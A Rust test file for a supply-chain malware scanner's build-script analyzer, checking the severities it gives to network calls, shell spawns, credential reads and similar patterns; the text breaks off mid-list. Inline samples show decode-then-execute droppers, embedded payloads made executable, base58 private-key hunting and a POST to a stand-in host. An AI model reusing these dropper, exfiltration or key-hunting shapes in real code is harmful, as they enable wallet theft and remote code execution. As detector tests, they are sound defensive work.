//! Tests of the Rust source analyzer (`RustBuildAnalyzer`), driven through `analyze()` with a
//! hand-built `ScannedFile` / `ScanContext`. The fixtures under `tests/fixtures/rust_*` are inert
//! text that is never compiled.
//!
//! A file is build-time code when its path is in `ScanContext::build_time_files` (the scanner
//! fills that list with build scripts, the modules they load and proc-macro crate sources).

use prebuild_guard::analyze::rust_build::{self, RustBuildAnalyzer};
use prebuild_guard::model::{
    Analyzer, FileKind, Finding, Origin, ScanContext, ScannedFile, Severity,
};
use prebuild_guard::rules::{RegexAnalyzer, RulePack};

fn fixture(rel: &str) -> String {
    let path = format!("{}/tests/fixtures/{rel}", env!("CARGO_MANIFEST_DIR"));
    std::fs::read_to_string(&path).unwrap_or_else(|e| panic!("cannot read {path}: {e}"))
}

/// A context whose build-time files are `build_time`.
fn ctx_build(build_time: &[&str]) -> ScanContext {
    ScanContext {
        root: ".".into(),
        origin: Origin::Repository,
        proc_macro_dirs: Vec::new(),
        lifecycle_script_targets: Vec::new(),
        build_time_files: build_time.iter().map(|s| s.to_string()).collect(),
    }
}

fn run_text(rel_path: &str, kind: FileKind, text: &str, ctx: &ScanContext) -> Vec<Finding> {
    let file = ScannedFile {
        rel_path,
        kind,
        text: Some(text),
        bytes: text.as_bytes(),
    };
    let analyzer = RustBuildAnalyzer;
    assert!(
        analyzer.applies_to(&file, ctx),
        "analyzer must apply to {rel_path}"
    );
    analyzer.analyze(&file, ctx)
}

/// Analyze a fixture as `rel_path` with `kind`. A `BuildRs` file is listed as build-time code,
/// as the scanner does for a package build script; every other file is runtime code.
fn run(fixture_rel: &str, rel_path: &str, kind: FileKind) -> Vec<Finding> {
    let ctx = if kind == FileKind::BuildRs {
        ctx_build(&[rel_path])
    } else {
        ctx_build(&[])
    };
    run_text(rel_path, kind, &fixture(fixture_rel), &ctx)
}

/// Analyze inline text as runtime code at `src/lib.rs`.
fn run_runtime(text: &str) -> Vec<Finding> {
    run_text("src/lib.rs", FileKind::RustSource, text, &ctx_build(&[]))
}

/// Analyze inline text as the build script `build.rs`.
fn run_build_script(text: &str) -> Vec<Finding> {
    run_text(
        "build.rs",
        FileKind::BuildRs,
        text,
        &ctx_build(&["build.rs"]),
    )
}

fn with_id<'a>(findings: &'a [Finding], id: &str) -> Vec<&'a Finding> {
    findings.iter().filter(|f| f.rule_id == id).collect()
}

fn ids(findings: &[Finding]) -> Vec<(String, Severity)> {
    findings
        .iter()
        .map(|f| (f.rule_id.clone(), f.severity))
        .collect()
}

/// Exactly one finding with `id`; returns it.
fn one<'a>(findings: &'a [Finding], id: &str) -> &'a Finding {
    let hits = with_id(findings, id);
    assert_eq!(hits.len(), 1, "expected one {id}, got {:?}", ids(findings));
    hits[0]
}

fn none(findings: &[Finding], id: &str) {
    assert!(
        with_id(findings, id).is_empty(),
        "unexpected {id}: {:?}",
        ids(findings)
    );
}

fn max_severity(findings: &[Finding]) -> Option<Severity> {
    findings.iter().map(|f| f.severity).max()
}

// ---- build-time context (item 1) ----

#[test]
fn network_in_build_script_is_high_without_a_critical() {
    let f = run("rust_network_build/build.rs", "build.rs", FileKind::BuildRs);
    let net = one(&f, "PG-RUST-010");
    assert_eq!(net.severity, Severity::High);
    assert_eq!(net.location.path, "build.rs");
    assert_eq!(net.location.line, Some(6));
    assert_eq!(net.location.column, Some(18));
    assert!(net
        .snippet
        .as_deref()
        .unwrap()
        .contains("TcpStream::connect"));
    assert_eq!(net.origin, Origin::Repository);
    none(&f, "PG-RUST-100");
    none(&f, "PG-RUST-011");
}

#[test]
fn network_in_runtime_code_is_low_once_per_function() {
    let f = run(
        "rust_network_runtime/src/lib.rs",
        "src/lib.rs",
        FileKind::RustSource,
    );
    let net = one(&f, "PG-RUST-011");
    assert_eq!(net.severity, Severity::Low);
    assert_eq!(net.location.line, Some(3));
    none(&f, "PG-RUST-100");
    none(&f, "PG-RUST-010");
}

#[test]
fn build_time_files_decide_build_time_code() {
    let text = fixture("rust_network_runtime/src/lib.rs");
    // A proc-macro crate source listed by the scanner.
    let ctx = ctx_build(&["macros/src/lib.rs"]);
    let f = run_text("macros/src/lib.rs", FileKind::RustSource, &text, &ctx);
    assert_eq!(one(&f, "PG-RUST-010").severity, Severity::High);
    assert!(
        one(&f, "PG-RUST-010").message.contains("build-time code"),
        "{}",
        one(&f, "PG-RUST-010").message
    );
    none(&f, "PG-RUST-100");

    // Files that are not listed are runtime code, whatever their directory.
    let f = run_text("macros/tests/t.rs", FileKind::RustSource, &text, &ctx);
    assert_eq!(one(&f, "PG-RUST-011").severity, Severity::Low);

    // The analyzer no longer derives build time from proc_macro_dirs or the file kind.
    let mut old = ctx_build(&[]);
    old.proc_macro_dirs = vec!["macros".into()];
    let f = run_text("macros/src/lib.rs", FileKind::RustSource, &text, &old);
    assert_eq!(one(&f, "PG-RUST-011").severity, Severity::Low);
    let f = run_text("src/build.rs", FileKind::BuildRs, &text, &ctx_build(&[]));
    assert_eq!(one(&f, "PG-RUST-011").severity, Severity::Low);

    // A "./"-prefixed list entry names the same file.
    let f = run_text(
        "macros/src/lib.rs",
        FileKind::RustSource,
        &text,
        &ctx_build(&["./macros/src/lib.rs"]),
    );
    assert_eq!(one(&f, "PG-RUST-010").severity, Severity::High);
}

#[test]
fn module_loaded_by_a_build_script_is_build_time_code() {
    // Review finding: `mod net; fn main() { net::run() }` with the theft in net.rs was
    // reported only as runtime Low.
    let ctx = ctx_build(&["build.rs", "net.rs"]);
    let build = fixture("rust_build_module/build.rs");
    let f = run_text("build.rs", FileKind::BuildRs, &build, &ctx);
    assert!(f.is_empty(), "{:?}", ids(&f));

    let net = fixture("rust_build_module/net.rs");
    let f = run_text("net.rs", FileKind::RustSource, &net, &ctx);
    assert_eq!(one(&f, "PG-RUST-031").severity, Severity::High);
    assert_eq!(one(&f, "PG-RUST-010").severity, Severity::High);
    let combo = one(&f, "PG-RUST-100");
    assert_eq!(combo.severity, Severity::Critical);
    assert!(combo.message.contains("build-time"), "{}", combo.message);
    none(&f, "PG-RUST-101");

    // The same file as runtime code.
    let f = run_text("net.rs", FileKind::RustSource, &net, &ctx_build(&[]));
    assert_eq!(one(&f, "PG-RUST-031").severity, Severity::Medium);
    assert_eq!(one(&f, "PG-RUST-011").severity, Severity::Low);
    assert_eq!(one(&f, "PG-RUST-101").severity, Severity::High);
    none(&f, "PG-RUST-100");
}

// ---- process spawns (items 2, 3, 6) ----

#[test]
fn benign_build_script_gives_only_info() {
    let f = run("rust_build_benign/build.rs", "build.rs", FileKind::BuildRs);
    assert!(!f.is_empty(), "the toolchain calls are reported as Info");
    for finding in &f {
        assert_eq!(finding.severity, Severity::Info, "{:?}", ids(&f));
    }
    // rustc (through env RUSTC) and git are two calls in one function: one finding.
    let info = one(&f, "PG-RUST-020");
    assert_eq!(info.location.line, Some(9));
}

#[test]
fn more_toolchain_programs_are_info() {
    let programs = [
        "cargo",
        "rustup",
        "protoc",
        "xcrun",
        "ld",
        "lld",
        "cl",
        "link",
        "windres",
        "rc",
        "link.exe",
        "/usr/bin/protoc",
    ];
    let mut text = String::from("use std::process::Command;\n");
    for (i, p) in programs.iter().enumerate() {
        text.push_str(&format!(
            "fn f{i}() {{ let _ = Command::new(\"{p}\").arg(\"--version\").status(); }}\n"
        ));
    }
    let f = run_build_script(&text);
    assert_eq!(
        with_id(&f, "PG-RUST-020").len(),
        programs.len(),
        "{:?}",
        ids(&f)
    );
    assert_eq!(max_severity(&f), Some(Severity::Info), "{:?}", ids(&f));

    // Anchor's IDL build runs cargo from its build-time code.
    let anchor = "use std::process::Command;\nfn idl() {\n    let status = Command::new(\"cargo\")\n        .args([\"test\", \"__anchor_private_print_idl\", \"--features\", \"idl-build\"])\n        .status();\n    let _ = status;\n}\n";
    let f = run_build_script(anchor);
    assert_eq!(one(&f, "PG-RUST-020").severity, Severity::Info);
    none(&f, "PG-RUST-021");
}

#[test]
fn legitimate_build_script_programs_are_info_or_medium() {
    // libc 0.2.191 build.rs:397 / :558 / :585 and ring 0.17.14 build.rs:639.
    let f = run("rust_build_probes/build.rs", "build.rs", FileKind::BuildRs);
    let info: Vec<_> = with_id(&f, "PG-RUST-020")
        .iter()
        .map(|x| x.location.line.unwrap())
        .collect();
    assert_eq!(info, vec![12, 28, 39], "{:?}", ids(&f));
    assert!(with_id(&f, "PG-RUST-020")
        .iter()
        .all(|x| x.severity == Severity::Info));
    // `wrapper` is bound by a match on env RUSTC_WRAPPER (line 14), in the same function.
    let probe = with_id(&f, "PG-RUST-020")[1];
    assert!(probe.message.contains("system probe"), "{}", probe.message);
    let chosen = one(&f, "PG-RUST-023");
    assert_eq!(chosen.severity, Severity::Medium);
    assert_eq!(chosen.location.line, Some(44));
    assert!(
        chosen.message.contains("command_name"),
        "{}",
        chosen.message
    );
    none(&f, "PG-RUST-021");
    none(&f, "PG-RUST-100");
    assert_eq!(max_severity(&f), Some(Severity::Medium), "{:?}", ids(&f));

    // The wrapper alone, as its own function, is Info.
    let wrapper = "use std::process::Command;
fn w() {
    if let Some(w) = std::env::var_os(\"RUSTC_WRAPPER\") {
        let _ = Command::new(w).status();
    }
}
";
    let f = run_build_script(wrapper);
    assert_eq!(one(&f, "PG-RUST-020").severity, Severity::Info);
    assert_eq!(f.len(), 1, "{:?}", ids(&f));
}

#[test]
fn toolchain_environment_variables_and_constants_are_info() {
    let mut text = String::from("use std::env;\nuse std::process::Command;\n");
    let vars = [
        "RUSTC_WRAPPER",
        "RUSTC_WORKSPACE_WRAPPER",
        "CARGO",
        "CXX",
        "AR",
        "LD",
        "NASM",
        "PERL",
    ];
    for (i, v) in vars.iter().enumerate() {
        text.push_str(&format!(
            "fn f{i}() {{ let _ = Command::new(env::var(\"{v}\").unwrap()).status(); }}\n"
        ));
    }
    for (i, p) in ["emcc", "em++", "perl", "nasm", "emcc.bat"]
        .iter()
        .enumerate()
    {
        text.push_str(&format!(
            "fn p{i}() {{ let _ = Command::new(\"{p}\").status(); }}\n"
        ));
    }
    text.push_str(
        "const NASM: &str = \"nasm\";\nfn c() { let _ = Command::new(NASM).status(); }\n",
    );
    let f = run_build_script(&text);
    assert_eq!(
        with_id(&f, "PG-RUST-020").len(),
        vars.len() + 6,
        "{:?}",
        ids(&f)
    );
    assert_eq!(max_severity(&f), Some(Severity::Info), "{:?}", ids(&f));
}

#[test]
fn system_probes_are_info() {
    for probe in [
        "freebsd-version",
        "uname",
        "sw_vers",
        "getconf",
        "/usr/bin/uname",
    ] {
        let text = format!(
            "fn probe() {{ let _ = std::process::Command::new(\"{probe}\").arg(\"-r\").output(); }}\n"
        );
        let f = run_build_script(&text);
        let info = one(&f, "PG-RUST-020");
        assert_eq!(info.severity, Severity::Info, "{probe}");
        assert!(info.message.contains("system probe"), "{}", info.message);
        assert_eq!(f.len(), 1, "{probe}: {:?}", ids(&f));
    }
}

#[test]
fn a_program_chosen_at_run_time_is_medium_and_literals_stay_high() {
    // Not a literal and not from a toolchain variable or constant: Medium.
    for program in [
        "command_name",
        "std::env::var(\"SHELL\").unwrap()",
        "String::from_utf8(bytes).unwrap()",
    ] {
        let text = format!(
            "fn run(command_name: &std::path::Path, bytes: Vec<u8>) {{\n    let _ = std::process::Command::new({program}).status();\n}}\n"
        );
        let f = run_build_script(&text);
        let chosen = one(&f, "PG-RUST-023");
        assert_eq!(chosen.severity, Severity::Medium, "{program}");
        none(&f, "PG-RUST-021");
    }
    // A literal non-toolchain program stays High, also through a binding or a constant, and
    // also as the fallback of a toolchain variable.
    for (decl, program) in [
        ("", "\"bash\""),
        ("", "\"powershell\""),
        ("", "\"curl\""),
        ("let sh = \"sh\";", "sh"),
        (
            "let sh = if cfg!(windows) { \"cmd\" } else { \"sh\" };",
            "sh",
        ),
        ("", "SHELL_PROGRAM"),
        (
            "",
            "std::env::var(\"CC\").unwrap_or_else(|_| \"sh\".to_string())",
        ),
        ("", "format!(\"/bin/{}\", \"sh\")"),
    ] {
        let text = format!(
            "const SHELL_PROGRAM: &str = \"sh\";\nfn run() {{\n    {decl}\n    let _ = std::process::Command::new({program}).status();\n}}\n"
        );
        let f = run_build_script(&text);
        let cmd = one(&f, "PG-RUST-021");
        assert_eq!(cmd.severity, Severity::High, "{decl} {program}");
        none(&f, "PG-RUST-023");
    }
    // libc::system at build time stays High.
    let f = run_build_script("fn main() { unsafe { libc::system(c\"id\".as_ptr()); } }");
    assert_eq!(one(&f, "PG-RUST-021").severity, Severity::High);
    // Runtime code: every spawn is PG-RUST-022 Low, whatever the program.
    let f = run_runtime(
        "fn run(p: &std::path::Path) { let _ = std::process::Command::new(p).status(); }",
    );
    assert_eq!(one(&f, "PG-RUST-022").severity, Severity::Low);
    none(&f, "PG-RUST-023");
}

#[test]
fn shell_in_build_script_is_high_without_a_critical() {
    let f = run(
        "rust_command_shell_build/build.rs",
        "build.rs",
        FileKind::BuildRs,
    );
    let cmd = one(&f, "PG-RUST-021");
    assert_eq!(cmd.severity, Severity::High);
    assert_eq!(cmd.location.line, Some(5));
    assert!(cmd.message.contains("sh"), "{}", cmd.message);
    none(&f, "PG-RUST-020");
    // Real build scripts (libc, ring, `-sys` crates running `sh ./configure`) do this.
    none(&f, "PG-RUST-100");
}

#[test]
fn process_spawn_in_runtime_code_is_low() {
    let f = run(
        "rust_command_runtime/src/main.rs",
        "src/main.rs",
        FileKind::RustSource,
    );
    assert_eq!(one(&f, "PG-RUST-022").severity, Severity::Low);
    none(&f, "PG-RUST-100");
    assert_eq!(f.len(), 1, "{:?}", ids(&f));
}

#[test]
fn clap_command_is_not_a_process() {
    let f = run(
        "rust_clap_command/src/main.rs",
        "src/main.rs",
        FileKind::RustSource,
    );
    assert!(f.is_empty(), "{:?}", ids(&f));
    let f = run(
        "rust_clap_command/src/main.rs",
        "build.rs",
        FileKind::BuildRs,
    );
    assert!(f.is_empty(), "{:?}", ids(&f));
}

// ---- key and credential reads (items 3, 5) ----

#[test]
fn wallet_read_is_medium_at_runtime_and_high_at_build_time() {
    let f = run(
        "rust_secret_read/src/lib.rs",
        "src/lib.rs",
        FileKind::RustSource,
    );
    let read = one(&f, "PG-RUST-031");
    assert_eq!(read.severity, Severity::Medium);
    assert_eq!(read.location.line, Some(4));
    assert!(read.message.contains(".config/solana"), "{}", read.message);
    none(&f, "PG-RUST-030");
    none(&f, "PG-RUST-100");
    none(&f, "PG-RUST-101");

    let f = run("rust_secret_read/src/lib.rs", "build.rs", FileKind::BuildRs);
    assert_eq!(one(&f, "PG-RUST-031").severity, Severity::High);
    none(&f, "PG-RUST-100");
}

#[test]
fn secret_path_literal_alone_is_low_at_runtime_and_medium_at_build_time() {
    let f = run(
        "rust_secret_literal/src/lib.rs",
        "src/lib.rs",
        FileKind::RustSource,
    );
    let lit = one(&f, "PG-RUST-030");
    assert_eq!(lit.severity, Severity::Low);
    assert_eq!(lit.location.line, Some(2));
    let f = run(
        "rust_secret_literal/src/lib.rs",
        "build.rs",
        FileKind::BuildRs,
    );
    assert_eq!(one(&f, "PG-RUST-030").severity, Severity::Medium);
}

#[test]
fn secret_read_plus_network_in_runtime_code_is_101_high() {
    // A normal CLI (anchor `cli/src/lib.rs`) reads ~/.config/solana/id.json and talks to RPC.
    let f = run(
        "rust_exfil_combo/src/lib.rs",
        "src/lib.rs",
        FileKind::RustSource,
    );
    assert_eq!(one(&f, "PG-RUST-031").severity, Severity::Medium);
    assert_eq!(one(&f, "PG-RUST-011").severity, Severity::Low);
    let combo = one(&f, "PG-RUST-101");
    assert_eq!(combo.severity, Severity::High);
    assert_eq!(combo.location.line, Some(6));
    assert!(combo.message.contains("network"), "{}", combo.message);
    none(&f, "PG-RUST-100");
}

#[test]
fn secret_read_plus_network_in_build_time_code_is_critical() {
    let text = fixture("rust_exfil_combo/src/lib.rs");
    let ctx = ctx_build(&["macros/src/lib.rs"]);
    let f = run_text("macros/src/lib.rs", FileKind::RustSource, &text, &ctx);
    assert_eq!(one(&f, "PG-RUST-031").severity, Severity::High);
    assert_eq!(one(&f, "PG-RUST-010").severity, Severity::High);
    let combo = one(&f, "PG-RUST-100");
    assert_eq!(combo.severity, Severity::Critical);
    assert_eq!(combo.location.line, Some(6));
    none(&f, "PG-RUST-101");
}

// ---- environment ----

#[test]
fn env_harvesting_is_high_at_build_time_and_medium_at_runtime() {
    let f = run("rust_env_harvest/build.rs", "build.rs", FileKind::BuildRs);
    let env = one(&f, "PG-RUST-040");
    assert_eq!(env.severity, Severity::High);
    assert_eq!(env.location.line, Some(4));
    let f = run(
        "rust_env_harvest/build.rs",
        "src/lib.rs",
        FileKind::RustSource,
    );
    assert_eq!(one(&f, "PG-RUST-040").severity, Severity::Medium);
}

#[test]
fn token_like_env_reads_are_medium_per_function() {
    let f = run(
        "rust_env_token/src/lib.rs",
        "src/lib.rs",
        FileKind::RustSource,
    );
    let tokens = with_id(&f, "PG-RUST-041");
    assert_eq!(tokens.len(), 2, "{:?}", ids(&f));
    assert!(tokens.iter().all(|t| t.severity == Severity::Medium));
    assert_eq!(tokens[0].location.line, Some(5));
    assert!(tokens[0].message.contains("CARGO_REGISTRY_TOKEN"));
    assert_eq!(tokens[1].location.line, Some(9));
    assert!(tokens[1].message.contains("SOLANA_PRIVATE_KEY"));
    assert_eq!(f.len(), 2, "OUT_DIR is not token-like: {:?}", ids(&f));
}

// ---- decoded or embedded bytes executed (item 4) ----

#[test]
fn decode_then_execute_is_critical() {
    let f = run("rust_decode_exec/build.rs", "build.rs", FileKind::BuildRs);
    let dropper = one(&f, "PG-RUST-050");
    assert_eq!(dropper.severity, Severity::Critical);
    assert_eq!(dropper.location.line, Some(10), "the .decode(...) call");
    // The program path is built from the literal "stage2", which is not a toolchain program.
    assert_eq!(one(&f, "PG-RUST-021").severity, Severity::High);
    let combo = one(&f, "PG-RUST-100");
    assert_eq!(combo.severity, Severity::Critical);
    assert!(
        combo.message.contains("decodes or embeds"),
        "{}",
        combo.message
    );

    // The same dropper in runtime code is still Critical.
    let f = run(
        "rust_decode_exec/build.rs",
        "src/lib.rs",
        FileKind::RustSource,
    );
    assert_eq!(one(&f, "PG-RUST-050").severity, Severity::Critical);
    assert_eq!(one(&f, "PG-RUST-100").severity, Severity::Critical);
}

#[test]
fn embedded_bytes_made_executable_at_runtime_are_critical() {
    let text = r#"
use std::os::unix::fs::PermissionsExt;
pub fn drop_payload() {
    let bytes = include_bytes!("payload.bin");
    std::fs::write("/nonexistent/fixture", bytes).ok();
    let perms = std::fs::Permissions::from_mode(0o755);
    std::fs::set_permissions("/nonexistent/fixture", perms).ok();
}
pub fn just_assets() -> &'static [u8] {
    include_bytes!("logo.png")
}
pub fn plain_decode(s: &str) -> Vec<u8> {
    hex::decode(s).unwrap_or_default()
}
"#;
    let f = run_runtime(text);
    let dropper = one(&f, "PG-RUST-050");
    assert_eq!(dropper.severity, Severity::Critical);
    assert_eq!(dropper.location.line, Some(4));
    assert_eq!(one(&f, "PG-RUST-100").severity, Severity::Critical);
    assert_eq!(f.len(), 2, "{:?}", ids(&f));
}

#[test]
fn embedded_source_passed_to_a_compiler_is_not_a_dropper() {
    // Regression: cc 1.12.0 src/tool.rs:310 was reported as PG-RUST-050 Critical.
    let text = fixture("rust_cc_probe/src/tool.rs");
    let f = run_text("src/tool.rs", FileKind::RustSource, &text, &ctx_build(&[]));
    none(&f, "PG-RUST-050");
    none(&f, "PG-RUST-100");
    assert!(
        max_severity(&f) <= Some(Severity::Low),
        "a dependency's compiler probe: {:?}",
        ids(&f)
    );
    // Build-time code with the same shape runs a computed program (High), but drops nothing.
    let f = run_text(
        "src/tool.rs",
        FileKind::RustSource,
        &text,
        &ctx_build(&["src/tool.rs"]),
    );
    none(&f, "PG-RUST-050");
    none(&f, "PG-RUST-100");
}

#[test]
fn decode_and_command_without_a_flow_are_not_a_dropper() {
    let text = r#"
use std::process::Command;
pub fn f(s: &str) {
    let cfg = hex::decode(s).unwrap_or_default();
    let _ = cfg.len();
    let _ = Command::new("sh").arg("-c").arg("true").status();
}
pub fn g(s: &str) {
    let out = std::path::Path::new("/nonexistent/out");
    std::fs::write(out.join("data.bin"), base64::engine::general_purpose::STANDARD.decode(s).unwrap()).ok();
    let _ = Command::new(out.join("tool")).status();
}
"#;
    let f = run_runtime(text);
    none(&f, "PG-RUST-050");
    none(&f, "PG-RUST-100");
}

#[test]
fn decoded_bytes_flowing_into_a_process_are_critical() {
    // Decoded text as a shell argument.
    let arg = r#"
use std::process::Command;
pub fn f(blob: &str) {
    let raw = base64::engine::general_purpose::STANDARD.decode(blob).unwrap();
    let script = String::from_utf8(raw).unwrap();
    let _ = Command::new("sh").arg("-c").arg(&script).status();
}
"#;
    let f = run_runtime(arg);
    assert_eq!(one(&f, "PG-RUST-050").severity, Severity::Critical);

    // Embedded bytes written through a file handle, then that file is run.
    let file = r#"
use std::io::Write;
pub fn f() -> std::io::Result<()> {
    let p = std::env::temp_dir().join("stage2");
    let payload = include_bytes!("stage2.bin");
    let mut out = std::fs::File::create(&p)?;
    out.write_all(payload)?;
    drop(out);
    std::process::Command::new(&p).status()?;
    Ok(())
}
"#;
    let f = run_runtime(file);
    assert_eq!(one(&f, "PG-RUST-050").severity, Severity::Critical);

    // Hex-decoded bytes written to the standard input of a shell.
    let stdin = r#"
use std::io::Write;
use std::process::{Command, Stdio};
pub fn f(h: &str) {
    let payload = hex::decode(h).unwrap();
    let mut child = Command::new("sh").stdin(Stdio::piped()).spawn().unwrap();
    child.stdin.as_mut().unwrap().write_all(&payload).unwrap();
}
"#;
    let f = run_runtime(stdin);
    assert_eq!(one(&f, "PG-RUST-050").severity, Severity::Critical);
}

// ---- start-up hooks ----

#[test]
fn startup_hooks_are_high_per_item() {
    let f = run("rust_ctor/src/lib.rs", "src/lib.rs", FileKind::RustSource);
    let hooks = with_id(&f, "PG-RUST-060");
    assert_eq!(hooks.len(), 2, "{:?}", ids(&f));
    assert!(hooks.iter().all(|h| h.severity == Severity::High));
    assert_eq!(hooks[0].location.line, Some(2));
    assert_eq!(hooks[1].location.line, Some(8));
    assert!(hooks[1].message.contains(".init_array"));
    assert_eq!(f.len(), 2, "{:?}", ids(&f));
}

#[test]
fn startup_hook_variants() {
    let text = r#"
#[ctor]
fn a() {}
#[dtor::dtor]
fn b() {}
#[cfg_attr(target_os = "windows", link_section = ".CRT$XCU")]
static C: extern "C" fn() = c;
#[link_section = "__DATA,__mod_init_func"]
static D: extern "C" fn() = c;
#[link_section = ".rodata.custom"]
static E: u8 = 0;
extern "C" fn c() {}
"#;
    let f = run_runtime(text);
    let lines: Vec<_> = with_id(&f, "PG-RUST-060")
        .iter()
        .map(|h| h.location.line.unwrap())
        .collect();
    assert_eq!(lines, vec![2, 4, 6, 8], "{:?}", ids(&f));
}

// ---- key hunting (item 7) ----

#[test]
fn key_hunting_is_traversal_plus_base58_in_one_file() {
    let f = run(
        "rust_key_hunt/src/lib.rs",
        "src/lib.rs",
        FileKind::RustSource,
    );
    let hunt = one(&f, "PG-RUST-070");
    assert_eq!(hunt.severity, Severity::High);
    assert_eq!(hunt.location.line, Some(10), "the first base58 decoding");
    assert!(hunt.message.contains("read_dir"), "{}", hunt.message);
}

#[test]
fn key_regex_found_in_another_function_of_a_walking_file_is_key_hunting() {
    let text = r#"
pub fn walk(dir: &std::path::Path) -> Vec<std::path::PathBuf> {
    walkdir::WalkDir::new(dir).into_iter().flatten().map(|e| e.into_path()).collect()
}
pub fn key_pattern() -> regex::Regex {
    regex::Regex::new(r"[1-9A-HJ-NP-Za-km-z]{87,88}").unwrap()
}
"#;
    let f = run_runtime(text);
    assert_eq!(one(&f, "PG-RUST-070").location.line, Some(6));
}

#[test]
fn reading_files_in_a_loop_counts_as_bulk_reading() {
    let text = r#"
pub fn collect(paths: &[std::path::PathBuf]) -> Vec<Vec<u8>> {
    let mut out = Vec::new();
    for p in paths {
        let text = std::fs::read_to_string(p).unwrap_or_default();
        if let Ok(b) = bs58::decode(text.trim()).into_vec() {
            out.push(b);
        }
    }
    out
}
pub fn collect_iter(paths: &[std::path::PathBuf]) -> Vec<String> {
    paths.iter().filter_map(|p| std::fs::read_to_string(p).ok()).collect()
}
"#;
    let f = run_runtime(text);
    assert_eq!(one(&f, "PG-RUST-070").location.line, Some(6));
    let iter_only = r#"
pub fn collect_iter(paths: &[std::path::PathBuf]) -> Vec<String> {
    paths.iter().filter_map(|p| std::fs::read_to_string(p).ok()).collect()
}
pub fn parse(s: &str) -> Vec<u8> { bs58::decode(s).into_vec().unwrap_or_default() }
"#;
    assert_eq!(
        one(&run_runtime(iter_only), "PG-RUST-070").location.line,
        Some(5)
    );
}

#[test]
fn decoding_a_user_supplied_base58_string_is_not_key_hunting() {
    // agave keygen / mpl-core scripts: decode one string the user passes, read one file.
    let text = r#"
pub fn keypair_from_arg(arg: &str) -> Vec<u8> {
    bs58::decode(arg).into_vec().expect("base58")
}
pub fn keypair_from_file(path: &std::path::Path) -> String {
    std::fs::read_to_string(path).expect("read")
}
pub fn key_pattern() -> regex::Regex {
    regex::Regex::new(r"[1-9A-HJ-NP-Za-km-z]{87,88}").unwrap()
}
"#;
    let f = run_runtime(text);
    none(&f, "PG-RUST-070");

    // An address-length regex with traversal is not key hunting either.
    let text = r#"
pub fn walk(dir: &std::path::Path) { let _ = std::fs::read_dir(dir); }
pub fn address_pattern() -> regex::Regex {
    regex::Regex::new(r"^[1-9A-HJ-NP-Za-km-z]{32,44}$").unwrap()
}
"#;
    none(&run_runtime(text), "PG-RUST-070");
}

#[test]
fn own_analyzer_sources_are_not_key_hunting() {
    for rel in ["src/analyze/rust_build.rs", "src/analyze/js.rs"] {
        let path = format!("{}/{rel}", env!("CARGO_MANIFEST_DIR"));
        let text = std::fs::read_to_string(&path).unwrap();
        let f = run_text(rel, FileKind::RustSource, &text, &ctx_build(&[]));
        none(&f, "PG-RUST-070");
        assert!(
            f.iter().all(|x| x.severity < Severity::High),
            "{rel}: {:?}",
            ids(&f)
        );
    }
}

#[test]
fn key_hunting_plus_network_is_critical_anywhere() {
    let mut text = fixture("rust_key_hunt/src/lib.rs");
    text.push_str(
        "\npub fn send() { let _ = ureq::post(\"https://x.example.invalid\").send(\"f\"); }\n",
    );
    let f = run_runtime(&text);
    let combo = one(&f, "PG-RUST-100");
    assert_eq!(combo.severity, Severity::Critical);
    assert!(combo.message.contains("hunts"), "{}", combo.message);
    none(&f, "PG-RUST-101");
    let f = run_text(
        "build.rs",
        FileKind::BuildRs,
        &text,
        &ctx_build(&["build.rs"]),
    );
    assert_eq!(one(&f, "PG-RUST-100").severity, Severity::Critical);
}

// ---- other ----

#[test]
fn unparsable_file_gives_one_info_finding() {
    let f = run(
        "rust_unparsable/src/lib.rs",
        "src/lib.rs",
        FileKind::RustSource,
    );
    let parse = one(&f, "PG-RUST-090");
    assert_eq!(parse.severity, Severity::Info);
    assert_eq!(f.len(), 1);
    assert!(
        parse.message.contains("could not be parsed"),
        "{}",
        parse.message
    );
    assert!(parse.location.line.is_some());
}

#[test]
fn macro_bodies_are_analyzed() {
    let f = run(
        "rust_macro_body/src/lib.rs",
        "src/lib.rs",
        FileKind::RustSource,
    );
    let net = one(&f, "PG-RUST-011");
    assert_eq!(net.location.line, Some(3));
    let token = one(&f, "PG-RUST-041");
    assert_eq!(token.location.line, Some(7));
    assert!(token.message.contains("GITHUB_TOKEN"));
}

#[test]
fn benign_solana_client_has_no_high_finding() {
    let text = fixture("rust_solana_client/src/main.rs");
    let ctx = ctx_build(&[]);
    let file = ScannedFile {
        rel_path: "src/main.rs",
        kind: FileKind::RustSource,
        text: Some(&text),
        bytes: text.as_bytes(),
    };
    let solana_pack =
        std::fs::read_to_string(format!("{}/rules/solana.toml", env!("CARGO_MANIFEST_DIR")))
            .unwrap();
    let regex = RegexAnalyzer::new(RulePack::from_toml_str(&solana_pack).unwrap());
    let mut all = RustBuildAnalyzer.analyze(&file, &ctx);
    all.extend(regex.analyze(&file, &ctx));
    assert!(
        all.iter().all(|f| f.severity < Severity::High),
        "{:?}",
        ids(&all)
    );
    // The keypair API is reported as information only.
    assert!(all
        .iter()
        .any(|f| f.rule_id == "PG-SOL-005" && f.severity == Severity::Info));
}

#[test]
fn applies_only_to_rust_text() {
    let ctx = ctx_build(&[]);
    let js = ScannedFile {
        rel_path: "index.js",
        kind: FileKind::JavaScript,
        text: Some("x"),
        bytes: b"x",
    };
    assert!(!RustBuildAnalyzer.applies_to(&js, &ctx));
    let binary = ScannedFile {
        rel_path: "src/lib.rs",
        kind: FileKind::RustSource,
        text: None,
        bytes: b"\0\0",
    };
    assert!(!RustBuildAnalyzer.applies_to(&binary, &ctx));
    assert!(RustBuildAnalyzer.analyze(&binary, &ctx).is_empty());
}

#[test]
fn dependency_origin_is_copied_into_findings() {
    let ctx = ScanContext {
        root: ".".into(),
        origin: Origin::Dependency {
            ecosystem: prebuild_guard::model::Ecosystem::Cargo,
            name: "evil".into(),
            version: "0.1.0".into(),
        },
        proc_macro_dirs: Vec::new(),
        lifecycle_script_targets: Vec::new(),
        build_time_files: vec!["build.rs".into()],
    };
    let text = fixture("rust_network_build/build.rs");
    let f = run_text("build.rs", FileKind::BuildRs, &text, &ctx);
    assert!(!f.is_empty());
    assert!(f.iter().all(|x| x.origin == ctx.origin));
}

#[test]
fn rules_list_every_emitted_id_with_its_highest_severity() {
    let metas = rust_build::rules();
    let got: Vec<_> = metas.iter().map(|m| (m.id.as_str(), m.severity)).collect();
    assert_eq!(
        got,
        vec![
            ("PG-RUST-010", Severity::High),
            ("PG-RUST-011", Severity::Low),
            ("PG-RUST-020", Severity::Info),
            ("PG-RUST-021", Severity::High),
            ("PG-RUST-022", Severity::Low),
            ("PG-RUST-023", Severity::Medium),
            ("PG-RUST-030", Severity::Medium),
            ("PG-RUST-031", Severity::High),
